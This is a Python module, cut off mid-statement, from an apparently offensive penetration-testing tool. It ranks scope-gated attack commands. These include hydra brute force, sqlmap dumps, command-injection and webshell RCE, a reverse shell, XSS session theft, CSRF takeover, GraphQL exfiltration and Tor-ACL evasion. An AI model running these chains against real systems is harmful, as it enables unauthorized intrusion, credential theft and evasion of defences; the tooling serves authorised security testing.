"""Stage-2 exploit path recipe forest (``_exploit_path_recipes_impl``).

Moved out of runtime so propose/drain and recipe ranking change together.
Late-imports runtime builders/stampers to avoid cycles. Runtime re-exports.
"""

from __future__ import annotations

from typing import Any, Iterable

def _exploit_path_recipes_impl(
    state: Any,
    *,
    approved_targets: Iterable[str],
    limit: int = 12,
) -> list[dict[str, str]]:
    """Stage 2 CONFIRM-only exploit recipes — app-class attack trees first.

    Depth before breadth: login → post-auth modules (SQLi/XSS/CSRF/…) → generics.
    Public entry: ``blazar_core.exploit_recipes.exploit_path_recipes`` (N8.6).
    """
    from blazar_core.product_edition import is_recon_beta

    if is_recon_beta():
        # Recon Beta: recipe forest must not act (empty tip tree).
        return []
    from blazar_core import runtime as _rt
    g = globals()
    for _name in dir(_rt):
        if _name.startswith("__") or _name == "_exploit_path_recipes_impl":
            continue
        g[_name] = getattr(_rt, _name)
    try:
        from blazar_core.exploit_recipes import (
            DEFAULT_RECIPE_LIMIT,
            finalize_recipe_list,
            sort_recipes_access_first,
        )

        g["sort_recipes_access_first"] = sort_recipes_access_first
        g["finalize_recipe_list"] = finalize_recipe_list
        g["DEFAULT_RECIPE_LIMIT"] = DEFAULT_RECIPE_LIMIT
    except Exception:
        pass
    try:
        from blazar_core.deep_toolkit_wire import ensure_deep_toolkit_wire as _wire

        g["ensure_deep_toolkit_wire"] = _wire
    except Exception:
        pass
    from blazar_core.exploit_recipes import (
        DEFAULT_RECIPE_LIMIT,
        add_docker_lab_attack_recipes,
        finalize_recipe_list,
    )

    host = primary_assessment_target(approved_targets)
    if not host:
        return []
    # U2: sync class/hypotheses BEFORE surface gate so candidate tags can heal walls.
    sync_app_class_and_hypotheses(state, approved_targets=approved_targets)
    # N49: under deep default, stamp REST/BFLA/CORS/GHDB + matrix before recipes.
    try:
        from blazar_core.deep_toolkit_wire import ensure_deep_toolkit_wire

        ensure_deep_toolkit_wire(state, approved_targets=approved_targets)
    except Exception:  # noqa: BLE001 — fail-open propose
        pass
    # HTTP hung / empty surface / auth wall: fail-fast before class probe GETs.
    # Pass approved so known lab stubs (Gruyere) clear false empty_surface.
    # http_unreachable: try ordered in-SCOPE bypasses once more (headers-stamped
    # cases) before permanent Stage-2 abort; CONFIRM egress when Tor ACL likely.
    if http_unreachable_active(state):
        try:
            from blazar_core.http_unreachable_bypass import (
                maybe_run_http_unreachable_bypass,
            )

            approved_list = (
                approved_targets
                if isinstance(approved_targets, list)
                else list(approved_targets or ())
            )
            maybe_run_http_unreachable_bypass(state, approved_list)
            if isinstance(approved_targets, list) and approved_list != list(
                approved_targets
            ):
                approved_targets[:] = list(approved_list)
        except Exception:  # noqa: BLE001
            pass
    skip_code = web_attack_block_code(state, approved_targets=approved_targets)
    skip_http = (
        http_attack_skip_reason(state, approved_targets=approved_targets)
        if skip_code
        else None
    )
    if skip_http and skip_code:
        blocked = [
            {
                "tool": "status",
                "command": "",
                "gate": "info",
                "note": skip_http,
                "path": "/",
                "vector": skip_code,
            }
        ]
        if skip_code == "http_unreachable":
            try:
                from blazar_core.http_unreachable_bypass import egress_confirm_recipes

                blocked.extend(
                    egress_confirm_recipes(state, approved_targets)
                )
            except Exception:  # noqa: BLE001
                pass
        return blocked[: max(1, int(limit))]
    tags = _finding_tags(state)
    scheme, authority = assessment_http_authority(approved_targets, state)
    auth_host, auth_port = _authority_host_port(authority)
    web_only = operator_web_only_scope(approved_targets)
    redis_focus = operator_redis_focus(approved_targets)
    app_cls = infer_app_class(state)
    already_cmds = {" ".join(cmd.split()) for cmd in state.executed_commands}
    recipes: list[dict[str, str]] = []

    def add(
        tool: str,
        command: str,
        gate: str,
        note: str,
        path: str = "",
        *,
        vector: str = "",
        param: str = "",
        auth_role: str = "",
    ) -> None:
        key = " ".join((command or "").split())
        if not key or key in already_cmds:
            return
        if any(item.get("command") == command for item in recipes):
            return
        # Refuse recipes that name hosts outside approved SCOPE (e.g. sticky
        # redirect / prior-session bleed like www.1shows.org vs 67movies.nl).
        named = extract_named_targets(command)
        if named and not _scope_allows(named, approved_targets):
            return
        row: dict[str, str] = {
            "tool": tool,
            "command": command,
            "gate": gate,
            "note": note,
            "path": path,
            "vector": vector,
        }
        if param:
            row["param"] = param
        if auth_role:
            row["auth_role"] = auth_role
        recipes.append(row)

    origin = (
        primary_web_base_url(approved_targets)
        or primary_web_origin(approved_targets)
        or f"{scheme}://{authority or host}"
    )
    # U4/N9: nuclei CVE/product → CONFIRM searchsploit + registry host PoC + param canaries.
    if tags & {"nuclei_hits", "nuclei_fingerprint", "cve_candidate"}:
        from blazar_core.cve_chain import nuclei_cve_confirm_recipes

        for recipe in nuclei_cve_confirm_recipes(
            state,
            approved_targets=approved_targets,
            build_searchsploit_query_fn=build_searchsploit_query,
            build_searchsploit_exploit_fn=build_searchsploit_exploit,
            tool_binary_available_fn=tool_binary_available,
            already_cmds=already_cmds,
            limit=6,
        ):
            add(
                str(recipe.get("tool", "searchsploit")),
                str(recipe.get("command", "")),
                str(recipe.get("gate", "confirm")),
                str(recipe.get("note", "")),
                str(recipe.get("path", "/")),
                vector=str(recipe.get("vector", "cve_searchsploit")),
            )
        # N8.4/N9.4: CVE_HOST_POC_REGISTRY → CONFIRM scoped host PoC (oracle gates Access).
        from blazar_core.cve_chain import cve_host_poc_confirm_recipes

        for recipe in cve_host_poc_confirm_recipes(
            state,
            approved_targets=approved_targets,
            tool_binary_available_fn=tool_binary_available,
            already_cmds=already_cmds,
            limit=3,
        ):
            add(
                str(recipe.get("tool", "nuclei")),
                str(recipe.get("command", "")),
                str(recipe.get("gate", "confirm")),
                str(recipe.get("note", "")),
                str(recipe.get("path", "/")),
                vector=str(recipe.get("vector", "cve_host_poc")),
            )
    # N56: PHP2Shell version-window → CONFIRM nuclei/searchsploit (never silent auto-RCE).
    if tags & {"php2shell_candidate", "php_evidenced", "php_version", "cve_candidate"}:
        try:
            from blazar_core.php2shell import php2shell_confirm_recipes

            for recipe in php2shell_confirm_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds=already_cmds,
                limit=4,
            ):
                add(
                    str(recipe.get("tool", "nuclei")),
                    str(recipe.get("command", "")),
                    str(recipe.get("gate", "confirm")),
                    str(recipe.get("note", "")),
                    str(recipe.get("path", "/")),
                    vector=str(recipe.get("vector", "php2shell")),
                )
        except Exception:  # noqa: BLE001
            pass
    # N61: DefaultCreds product match → CONFIRM hydra/login ≤100k (defaults≠Access).
    if tags & {"default_creds_candidate", "login_candidate", "web_fingerprint", "app_class"}:
        try:
            from blazar_core.default_creds import default_creds_confirm_recipes

            for recipe in default_creds_confirm_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds=already_cmds,
                limit=4,
                ensure_cap_fn=ensure_hydra_wordlist_cap,
            ):
                add(
                    str(recipe.get("tool", "hydra")),
                    str(recipe.get("command", "")),
                    str(recipe.get("gate", "confirm")),
                    str(recipe.get("note", "")),
                    str(recipe.get("path", "/")),
                    vector=str(recipe.get("vector", "default_creds")),
                )
        except Exception:  # noqa: BLE001
            pass
    # N63: PeiQi/Goby selective CVE → CONFIRM nuclei/searchsploit (≠ Access).
    if tags & {
        "peiqi_goby_cve_candidate",
        "cve_candidate",
        "web_fingerprint",
        "stack_fingerprint",
        "nuclei_hits",
    }:
        try:
            from blazar_core.peiqi_goby_cve import peiqi_goby_confirm_recipes

            for recipe in peiqi_goby_confirm_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds=already_cmds,
                limit=4,
            ):
                add(
                    str(recipe.get("tool", "nuclei")),
                    str(recipe.get("command", "")),
                    str(recipe.get("gate", "confirm")),
                    str(recipe.get("note", "")),
                    str(recipe.get("path", "/")),
                    vector=str(recipe.get("vector", "peiqi_goby_cve")),
                )
        except Exception:  # noqa: BLE001
            pass
    # N67: CISA KEV curated → CONFIRM nuclei kev/cisa + searchsploit deepen (≠ Access).
    if tags & {
        "kev_candidate",
        "cve_candidate",
        "web_fingerprint",
        "stack_fingerprint",
        "nuclei_hits",
        "searchsploit_path",
    }:
        try:
            from blazar_core.kev_feed import kev_confirm_recipes

            for recipe in kev_confirm_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds=already_cmds,
                limit=6,
                build_searchsploit_exploit_fn=build_searchsploit_exploit,
            ):
                add(
                    str(recipe.get("tool", "nuclei")),
                    str(recipe.get("command", "")),
                    str(recipe.get("gate", "confirm")),
                    str(recipe.get("note", "")),
                    str(recipe.get("path", "/")),
                    vector=str(recipe.get("vector", "kev_nuclei_tags")),
                )
        except Exception:  # noqa: BLE001
            pass
    # N72: trusted CVE intel → fast retest recipes ranked above pad (intel≠Access).
    if tags & {
        "cve_intel_trusted",
        "kev_candidate",
        "peiqi_goby_cve_candidate",
        "cve_candidate",
        "php2shell_candidate",
    }:
        try:
            from blazar_core.cve_intel import cve_intel_fast_retest_recipes

            for recipe in cve_intel_fast_retest_recipes(
                state,
                approved_targets=approved_targets,
                tool_binary_available_fn=tool_binary_available,
                already_cmds=already_cmds,
                limit=8,
            ):
                add(
                    str(recipe.get("tool", "nuclei")),
                    str(recipe.get("command", "")),
                    str(recipe.get("gate", "confirm")),
                    str(recipe.get("note", "")),
                    str(recipe.get("path", "/")),
                    vector=str(recipe.get("vector", "cve_intel_retest")),
                )
        except Exception:  # noqa: BLE001
            pass
    # N73: fingerprint → EPSS/KEV prioritize + curl verify tip (never Burp; ≠ Access).
    if tags & {
        "epss_signal",
        "kev_candidate",
        "cve_candidate",
        "cve_intel_trusted",
        "tech_cve_enrich",
        "web_fingerprint",
        "stack_fingerprint",
        "nuclei_hits",
    }:
        try:
            from blazar_core.epss_feed import (
                enrich_tech_fingerprint_to_cve,
                prioritize_cve_queries,
                session_cve_ids,
            )
            from blazar_core.cve_chain import scoped_origin

            enrich_tech_fingerprint_to_cve(
                state,
                source="n73_recipe_drain",
            )
            origin_n73 = scoped_origin(approved_targets) or origin
            ranked_ids = prioritize_cve_queries(
                state, session_cve_ids(state), limit=4
            )
            if origin_n73 and ranked_ids:
                top = ranked_ids[0]
                # Manual verify rail: curl first (CONFIRM); ZAP stays separate pad.
                curl_cmd = f"curl -sS -D- -o /dev/null --max-time 15 {origin_n73}/"
                curl_key = " ".join(curl_cmd.split())
                if curl_key not in already_cmds:
                    add(
                        "curl",
                        curl_cmd,
                        "confirm",
                        (
                            f"N73 EPSS/KEV prioritize → verify {top} with curl "
                            "(CONFIRM; EPSS/KEV/nuclei≠Access; never Burp; "
                            "ZAP under CONFIRM for deeper web assess)"
                        )[:220],
                        "/",
                        vector="epss_cve_verify",
                    )
        except Exception:  # noqa: BLE001
            pass
    # N9.3 multi-pass nuclei (tech → CVE fanout) after Stage-2 evidence.
    if (
        origin
        and tool_binary_available("nuclei")
        and tags & {"web_fingerprint", "http_headers", "stack_fingerprint", "content_paths", "http_body"}
        and "nuclei_tech_done" not in tags
    ):
        tech_cmd = build_nuclei_tech_pass(origin)
        if " ".join(tech_cmd.split()) not in already_cmds:
            add(
                "nuclei",
                tech_cmd,
                "stage2_auto",
                "N9 nuclei tech/fingerprint pass (feeds stack map; fingerprint≠Access)",
                "/",
                vector="nuclei_tech",
            )
    if (
        origin
        and tool_binary_available("nuclei")
        and tags & {"nuclei_fingerprint", "stack_fingerprint", "cve_candidate", "nuclei_hits"}
        and "nuclei_cve_fanout_done" not in tags
    ):
        from blazar_core.cve_chain import stack_nuclei_tags

        tag_join = ",".join(stack_nuclei_tags(state) or ["cve", "exposure"])
        fanout_cmd = build_nuclei_cve_fanout(origin, tags=tag_join)
        if " ".join(fanout_cmd.split()) not in already_cmds:
            add(
                "nuclei",
                fanout_cmd,
                "stage2_auto",
                "N9 nuclei CVE/exposures fanout (multi-CVE stamp; Access still U1)",
                "/",
                vector="nuclei_cve_fanout",
            )
    # N9.5: CONFIRM param risk routing parallel to CVE track.
    if origin and tags & {
        "ssrf_candidate",
        "idor_candidate",
        "lfi_candidate",
        "xss_candidate",
        "sqli_candidate",
        "http_body",
        "cmdi_candidate",
    }:
        from blazar_core.param_harvest import param_risk_confirm_recipes

        for recipe in param_risk_confirm_recipes(
            state,
            origin=origin,
            tool_binary_available_fn=tool_binary_available,
            already_cmds=already_cmds,
            limit=8,
        ):
            add(
                str(recipe.get("tool", "blazar-probe")),
                str(recipe.get("command", "")),
                str(recipe.get("gate", "confirm")),
                str(recipe.get("note", "")),
                str(recipe.get("path", "/")),
                vector=str(recipe.get("vector", "param_canary_inject")),
                param=str(recipe.get("param", "") or ""),
            )
    # N9.2/N35: soft-404 baselines + CONFIRM deep enum (raft/ffuf) + stack paths.
    # N30: recon deep; N31: also under attack deep / CONFIRM ALL (surface-first).
    # N35: deep enum queues after soft404 (never Stage-1 silent auto-raft).
    soft404_done = (
        "soft404_calibrated" in tags or "soft404_baseline_done" in tags
    )
    if (
        origin
        and (
            resolve_recon_profile(state=state) == "deep"
            or _session_rails_deep(state)
        )
        and (
            "shallow_content_discovery" in tags
            or bool(tags & {"content_discovery_done", "content_paths"})
        )
        and (
            "deep_enum_proposed" not in tags
            or not soft404_done
        )
    ):
        from blazar_core.surface_dig import (
            build_deep_gobuster_command,
            build_soft404_baseline_commands,
            stack_paths_for_fingerprint,
        )

        if not soft404_done:
            for bcmd in build_soft404_baseline_commands(origin, n=3)[:1]:
                if " ".join(bcmd.split()) in already_cmds:
                    continue
                add(
                    "blazar-surface",
                    bcmd,
                    "confirm",
                    "N9 soft-404 baseline calibration before deep enum (CONFIRM)",
                    "/",
                    vector="soft404_baseline",
                )
                break
        # Raft/ffuf only after soft404 baselines exist (N35) — not Stage-1 auto.
        deep_enum_queued = False
        if soft404_done and "deep_enum_proposed" not in tags:
            if tool_binary_available("gobuster"):
                deep_cmd = build_deep_gobuster_command(origin)
                if " ".join(deep_cmd.split()) not in already_cmds:
                    add(
                        "gobuster",
                        deep_cmd,
                        "confirm",
                        "N9/N35 deep content discovery (raft-medium; CONFIRM only — not Stage-1)",
                        "/",
                        vector="deep_enum",
                    )
                    deep_enum_queued = True
            if tool_binary_available("ffuf") and "ffuf_done" not in tags:
                try:
                    from blazar_core.parrot_tools import build_ffuf_dir

                    ffuf_cmd = build_ffuf_dir(origin)
                    if ffuf_cmd and " ".join(ffuf_cmd.split()) not in already_cmds:
                        add(
                            "ffuf",
                            ffuf_cmd,
                            "confirm",
                            "N35 deep enum ffuf (CONFIRM only — not Stage-1 auto-raft)",
                            "/",
                            vector="deep_enum",
                        )
                        deep_enum_queued = True
                except Exception:  # noqa: BLE001
                    pass
            if deep_enum_queued:
                upsert_finding(
                    state,
                    tag="deep_enum_proposed",
                    source="n35_deep_enum",
                    note=(
                        "CONFIRM deep enum (raft/ffuf) queued after soft404 "
                        "— not Stage-1 auto"
                    ),
                )
        fp_blob = " ".join(
            str(i.get("note", ""))
            for i in (getattr(state, "findings", []) or [])
            if str(i.get("tag", "")).lower()
            in {"web_fingerprint", "stack_fingerprint", "http_headers", "nuclei_fingerprint"}
        )
        if soft404_done or "deep_enum_proposed" in tags:
            for spath in stack_paths_for_fingerprint(fp_blob, limit=4):
                if tool_binary_available("whatweb"):
                    wcmd = f"whatweb --no-errors -a 1 {origin.rstrip('/')}{spath}"
                    if " ".join(wcmd.split()) in already_cmds:
                        continue
                    add(
                        "whatweb",
                        wcmd,
                        "confirm",
                        f"N9 stack-aware path probe {spath} (CONFIRM; fingerprint≠Access)",
                        spath,
                        vector="deep_enum",
                    )
    # Natas wargame: Basic-auth lab hosts — evidence-driven recipes (no spoilers).
    natas_hosts = [
        h
        for h in (
            (parse_scope_token(str(t)).get("host") or "").strip().lower()
            for t in approved_targets
        )
        if h.endswith("natas.labs.overthewire.org")
    ]
    if natas_hosts:
        if "natas_lab" not in tags:
            upsert_finding(
                state,
                tag="natas_lab",
                source="scope",
                note="Natas Basic-auth wargame hosts in SCOPE — evidence-driven level progression",
            )
        for nh in natas_hosts[:4]:
            user_m = re.match(r"(natas\d+)\.", nh)
            user = user_m.group(1) if user_m else "natas"
            add(
                "curl",
                f"curl -sS -I -u {user}: https://{nh}/",
                "confirm",
                (
                    f"Natas Basic-auth lab {nh} — operator supplies level password "
                    "(evidence-driven; stamp webshell/routes after proven access)"
                ),
                "/",
                vector="basic_auth",
            )
    # Narrow auth_done: nuclei/Werkzeug access_proof must not skip hydra/login.
    auth_done = bool(
        tags
        & {
            "auth_proven",
            "admin_access_proven",
            "auth_access_proof",
            "hydra_form_done",
            "hydra_basic_done",
        }
    )

    # Tor / App Engine edge ACL — remediate egress before wasting Stage 2 tree.
    if tags & {"egress_blocked_tor", "http_403", "tor_hostile_host"}:
        if "egress_fix_done" not in tags and "egress_remediated" not in tags:
            add(
                "blazar-egress",
                f"blazar-egress fix {origin.rstrip('/')}/",
                "confirm",
                "Stage 2 egress fix after Tor edge ACL 403 (changeid + clearnet probe) (CONFIRM)",
                "/",
                vector="egress_fix",
            )
        if "egress_changeid_done" not in tags:
            add(
                "anonsurf",
                "anonsurf changeid",
                "confirm",
                "New Tor circuit after target ACL'd current exit (CONFIRM)",
                "/",
                vector="egress_changeid",
            )
        if "egress_clearnet_restart_done" not in tags:
            add(
                "anonsurf",
                "sudo anonsurf restart",
                "confirm",
                (
                    "Re-apply Parrot clearnet gid bypass (CONFIRM; operator TTY) so "
                    "sg clearnet / Blazar can reach Tor-hostile hosts without "
                    "killing Tor for the whole box. (Alias: sudo anonsurf clearnet-bypass "
                    "once ops/anonsurf-clearnet-wrapper.sh is installed.)"
                ),
                "/",
                vector="egress_clearnet_restart",
            )
        if "egress_clearnet_done" not in tags:
            add(
                "anonsurf",
                "sudo anonsurf stop",
                "confirm",
                (
                    "Leave Tor transparent proxy for Tor-hostile target (CONFIRM; needs operator "
                    "TTY password). Prefer sudo anonsurf restart first. Re-enable with "
                    "sudo anonsurf start after engagement."
                ),
                "/",
                vector="egress_clearnet",
            )

    def path_url(path: str) -> str:
        return join_target_url(scheme, authority or host, path)

    def find_path(*needles: str) -> str:
        # Prefer needle order (callers put highest-value surfaces first), then path triage.
        ranked = list(
            prioritize_content_paths(state, limit=20, approved_targets=approved_targets)
        )
        extracted = [e.get("path") or "" for e in extract_session_paths(state, approved_host=host)]
        pool = ranked + [p for p in extracted if p and p not in ranked]
        for needle in needles:
            nlow = needle.lower()
            for entry in pool:
                if nlow in entry.lower():
                    return entry
        return ""

    def add_form_hydra() -> None:
        if not tool_binary_available("hydra"):
            return
        if auth_done or "hydra_form_done" in tags:
            return
        if not ("login_form" in tags or "login_candidate" in tags):
            return
        login_paths = login_candidate_paths(state, approved_targets=approved_targets)
        auth_only = set(auth_protected_paths(state, approved_targets=approved_targets))
        form_paths = [
            p
            for p in login_paths
            if path_looks_like_login(p) or path_triage_family(p) == "login"
        ]
        if "login_form" not in tags and tags & {"basic_auth", "auth_required"}:
            form_paths = [p for p in form_paths if p not in auth_only]
        # Never hydra /wp-login.php without WordPress evidence (Next.js misclass).
        wp_ok = wordpress_evidenced(state)
        form_paths = [
            p
            for p in form_paths
            if wp_ok
            or (
                "wp-login" not in p.lower()
                and "/wp-admin" not in p.lower()
            )
        ]
        # Prefer real login.php over sibling 404 seeds.
        preferred = [p for p in form_paths if p.lower().endswith("login.php")]
        path = (preferred or form_paths or [""])[0]
        if not path:
            return
        add(
            "hydra",
            build_hydra_http_post_form(
                auth_host or host, path, port=auth_port, state=state
            ),
            "confirm",
            f"Stage 2 form hydra on {path} (CONFIRM)",
            path,
            vector="form_auth",
        )

    def add_basic_hydra() -> None:
        if not tool_binary_available("hydra"):
            return
        if auth_done or "hydra_basic_done" in tags:
            return
        if not ("basic_auth" in tags or "auth_required" in tags):
            return
        paths = auth_protected_paths(state, approved_targets=approved_targets)
        if not paths:
            return
        path = paths[0]
        add(
            "hydra",
            build_hydra_http_basic(
                auth_host or host,
                path,
                use_https=scheme == "https" or _prefer_https(state),
                port=auth_port,
                state=state,
            ),
            "confirm",
            f"Stage 2 Basic-auth hydra on {path} (CONFIRM)",
            path,
            vector="basic_auth",
        )

    def add_sqlmap() -> None:
        injection_tags = {
            "sqli",
            "sql_injection",
            "injection",
            "sqlmap_hypothesis",
            "error_based_sqli",
            "blind_sqli",
        }
        if not tool_binary_available("sqlmap"):
            return
        if "sqlmap_done" in tags or "sqlmap_tested" in tags or "sqli_dumped" in tags:
            return
        # Failed blazar-attack sqli still warrants sqlmap --dump chase.
        if not (tags & injection_tags) and "sqli_attack_done" not in tags:
            return
        # Refuse redirect_to= / next= login wolves without a real injection surface.
        if not sqlmap_hypothesis_is_actionable(state) and "sqli_attack_done" not in tags:
            return
        target_url = ""
        for item in state.findings:
            note = str(item.get("note", ""))
            match = re.search(r"https?://[^\s\"']+\?[^\s\"']+", note, re.IGNORECASE)
            if not match:
                continue
            low_note = note.lower()
            if "sqli" in low_note or "hypothesis" in low_note:
                cand = match.group(0)
                if sqlmap_url_is_redirectish_only(cand):
                    continue
                target_url = cand
                break
        if not target_url:
            for item in state.findings:
                note = str(item.get("note", ""))
                match = re.search(r"https?://[^\s\"']+\?[^\s\"']+", note, re.IGNORECASE)
                if match:
                    cand = match.group(0)
                    if sqlmap_url_is_redirectish_only(cand):
                        continue
                    if sqlmap_url_has_injection_param(cand) or "sqli" in note.lower():
                        target_url = cand
                        break
        if not target_url:
            sqli_path = find_path("sqli", "vulnerabilities/sqli")
            if sqli_path:
                target_url = f"{path_url(sqli_path)}?id=1"
            else:
                # No actionable hypothesis URL — do not invent /?id=1 wolves.
                return
        note = "Stage 2 sqlmap on injection hypothesis (CONFIRM)"
        if resolve_operator_http_cookie(state) or "session_cookie_ready" in tags:
            note += " — using SESSION_COOKIE / BLAZAR_HTTP_COOKIE for post-auth"
        elif "auth_proven" in tags:
            note += " — set SESSION_COOKIE / BLAZAR_HTTP_COOKIE for post-auth accuracy"
        add(
            "sqlmap",
            build_sqlmap_scan(target_url, state),
            "confirm",
            note,
            "",
            vector="sqli",
        )

    def add_module_nuclei(path: str, *, vector: str, tags_opt: str = "", label: str = "") -> None:
        if not path or not tool_binary_available("nuclei"):
            return
        if path_is_dead(state, path):
            return
        if not should_propose_path_nuclei(state):
            return
        url = path_url(path)
        add(
            "nuclei",
            build_nuclei_scan(url, tags=tags_opt),
            "stage2_auto",
            label or f"Stage 2 module nuclei on {path} (Stage 2 auto)",
            path,
            vector=vector or "path_nuclei",
        )

    def add_searchsploit_preferred() -> None:
        if not tool_binary_available("searchsploit") or "searchsploit_done" in tags:
            return
        product = preferred_searchsploit_product(state)
        if not product and app_cls == "weblogic":
            product = "Oracle WebLogic"
        if not product and (redis_focus or app_cls == "redis"):
            product = "Redis"
        cmd = build_searchsploit_query(product) if product else ""
        if cmd:
            add(
                "searchsploit",
                cmd,
                "confirm",
                f"Stage 2 searchsploit list for {product!r} (CONFIRM; never -x)",
                "",
                vector="version_lookup",
            )

    # --- App-class attack trees (depth before breadth) ---
    if app_cls == "dvwa":
        # Offensive depth: login → RCE/webshell → SQLi dump (+ sqlmap chase) → XSS/CSRF.
        if tool_binary_available("blazar-attack"):
            if "admin_access_proven" not in tags and "auth_proven" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("login", origin),
                    "confirm",
                    "Stage 2 offensive: login + prove admin dashboard (CONFIRM)",
                    "/login.php",
                    vector="admin_access",
                )
                # Form hydra as parallel auth path before RCE/dump modules.
                add_form_hydra()
            # Gate on proof tags only — classification-miss must not permanently skip.
            if "cmdi_rce" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("cmdi", origin),
                    "confirm",
                    "Stage 2 offensive: command injection RCE (CONFIRM)",
                    "/vulnerabilities/exec/",
                    vector="cmdi",
                )
            if "webshell_rce" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("upload", origin),
                    "confirm",
                    "Stage 2 offensive: file-upload webshell RCE (CONFIRM)",
                    "/vulnerabilities/upload/",
                    vector="upload",
                )
            # R3: after RCE always offer standing — interactive LHOST prompt at CONFIRM.
            if (
                tags & {"cmdi_rce", "webshell_rce", "rce_proof"}
                and "standing_shell_fired" not in tags
            ):
                add(
                    "blazar-attack",
                    build_blazar_attack("standing", origin),
                    "confirm",
                    "Stage 2 offensive: standing reverse shell (CONFIRM; prompts for LHOST if unset)",
                    "/vulnerabilities/exec/",
                    vector="standing",
                )
            if "sqli_dumped" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("sqli", origin),
                    "confirm",
                    "Stage 2 offensive: authenticated SQLi user dump (CONFIRM)",
                    "/vulnerabilities/sqli/",
                    vector="sqli",
                )
            # Failed/incomplete module SQLi must chase sqlmap --dump before XSS/CSRF.
            if "sqli_dumped" not in tags:
                add_sqlmap()
            if "xss_exploited" not in tags and "xss_confirmed" not in tags:
                xss_path = find_path("xss_r", "xss", "vulnerabilities/xss") or "/vulnerabilities/xss_r/"
                add(
                    "blazar-attack",
                    build_blazar_attack("xss", origin),
                    "confirm",
                    f"Stage 2 offensive: XSS session-steal PoC on {xss_path} (CONFIRM)",
                    xss_path,
                    vector="xss",
                )
            if "csrf_exploited" not in tags and "csrf_confirmed" not in tags:
                csrf_path = find_path("csrf", "vulnerabilities/csrf") or "/vulnerabilities/csrf/"
                add(
                    "blazar-attack",
                    build_blazar_attack("csrf", origin),
                    "confirm",
                    f"Stage 2 offensive: CSRF account takeover on {csrf_path} (CONFIRM)",
                    csrf_path,
                    vector="csrf",
                )
        # Fallback recon-style probes when offensive engine unavailable.
        if not tool_binary_available("blazar-attack"):
            add_form_hydra()
            add_basic_hydra()
            add_sqlmap()
            xss_path = find_path("xss_r", "xss", "vulnerabilities/xss")
            if xss_path and "xss_tested" not in tags:
                if tool_binary_available("blazar-probe"):
                    add(
                        "blazar-probe",
                        build_blazar_probe("xss", path_url(xss_path)),
                        "confirm",
                        f"Stage 2 XSS reflection probe on {xss_path} (CONFIRM)",
                        xss_path,
                        vector="xss",
                    )
            csrf_path = find_path("csrf", "vulnerabilities/csrf")
            if csrf_path and "csrf_tested" not in tags:
                if tool_binary_available("blazar-probe"):
                    add(
                        "blazar-probe",
                        build_blazar_probe("csrf", path_url(csrf_path)),
                        "confirm",
                        f"Stage 2 CSRF surface probe on {csrf_path} (CONFIRM)",
                        csrf_path,
                        vector="csrf",
                    )
        phpinfo = find_path("phpinfo")
        if phpinfo:
            add_module_nuclei(phpinfo, vector="path_nuclei", label=f"Stage 2 F4 phpinfo nuclei on {phpinfo}")
        sec = find_path("security.php")
        if sec and tool_binary_available("whatweb"):
            # whatweb is auto elsewhere; skip gated whatweb
            pass
    elif app_cls == "graphql":
        # N11 offensive GraphQL tree: exfil → CMDi → SQLi → SSRF/IDOR → batch → XSS.
        gql = (
            find_path("/graphql")
            or find_path("api/graphql", "graphql")
            or find_path("graphiql", "playground")
            or "/graphql"
        )
        gql_url = path_url(gql) if gql else origin
        # Prefer API endpoint over IDE UI for blazar-attack / sqlmap.
        if any(tok in (gql or "").lower() for tok in ("graphiql", "playground")):
            gql_url = path_url("/graphql")
        if tool_binary_available("blazar-attack"):
            if "data_exfil" not in tags and "graphql_exfil_done" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("graphql_exfil", origin),
                    "confirm",
                    "Stage 2 offensive: GraphQL sensitive query exfil (CONFIRM)",
                    gql,
                    vector="graphql_exfil",
                )
            if "cmdi_rce" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("cmdi", origin),
                    "confirm",
                    "Stage 2 offensive: GraphQL schema-driven CMDi/RCE (CONFIRM)",
                    gql,
                    vector="cmdi",
                )
            if "sqli_dumped" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("sqli", origin),
                    "confirm",
                    "Stage 2 offensive: GraphQL credential dump / SQLi (CONFIRM)",
                    gql,
                    vector="sqli",
                )
            if "ssrf_oast_proven" not in tags and "ssrf_exploited" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("ssrf", origin),
                    "confirm",
                    "Stage 2 offensive: GraphQL resolver SSRF + OAST (CONFIRM)",
                    gql,
                    vector="graphql_ssrf",
                )
            if "idor_proven" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("idor", origin),
                    "confirm",
                    "Stage 2 offensive: GraphQL IDOR (+ dual-session B) (CONFIRM)",
                    gql,
                    vector="graphql_idor",
                )
            if "admin_access_proven" not in tags and "auth_proven" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("graphql_batch", origin),
                    "confirm",
                    "Stage 2 offensive: GraphQL alias-batch login brute (CONFIRM; ≤100k)",
                    gql,
                    vector="graphql_batch",
                )
            if "xss_exploited" not in tags and "xss_confirmed" not in tags:
                add(
                    "blazar-attack",
                    build_blazar_attack("xss", origin),
                    "confirm",
                    "Stage 2 offensive: GraphQL stored/reflected XSS (CONFIRM)",
                    gql,
                    vector="xss",
                )
        if "graphql_tested" not in tags:
            add_module_nuclei(
                gql if "graphiql" not in (gql or "").lower() else "/graphql",
                vector="graphql_probe",
                tags_opt="graphql",
                label=f"Stage 2 GraphQL-tagged nuclei on {gql}",
            )
        # sqlmap against GraphQL POST body — only after a live endpoint.
        # Never invent /graphql or treat a path seed as an injection hypothesis.
        from blazar_core.app_class import graphql_post_endpoint_live

        if (
            tool_binary_available("sqlmap")
            and "sqlmap_tested" not in tags
            and "sqlmap_done" not in tags
            and "sqli_dumped" not in tags
            and (
                graphql_post_endpoint_live(state)
                or sqlmap_hypothesis_is_actionable(state)
            )
        ):
            data = '{"query":"query { __typename }"}'
            sql_cmd = (
                f"sqlmap -u {shlex.quote(gql_url)} --method POST "
                f"--data={shlex.quote(data)} --batch --disable-coloring "
                f"--answers=follow=N --level=2 --risk=2 "
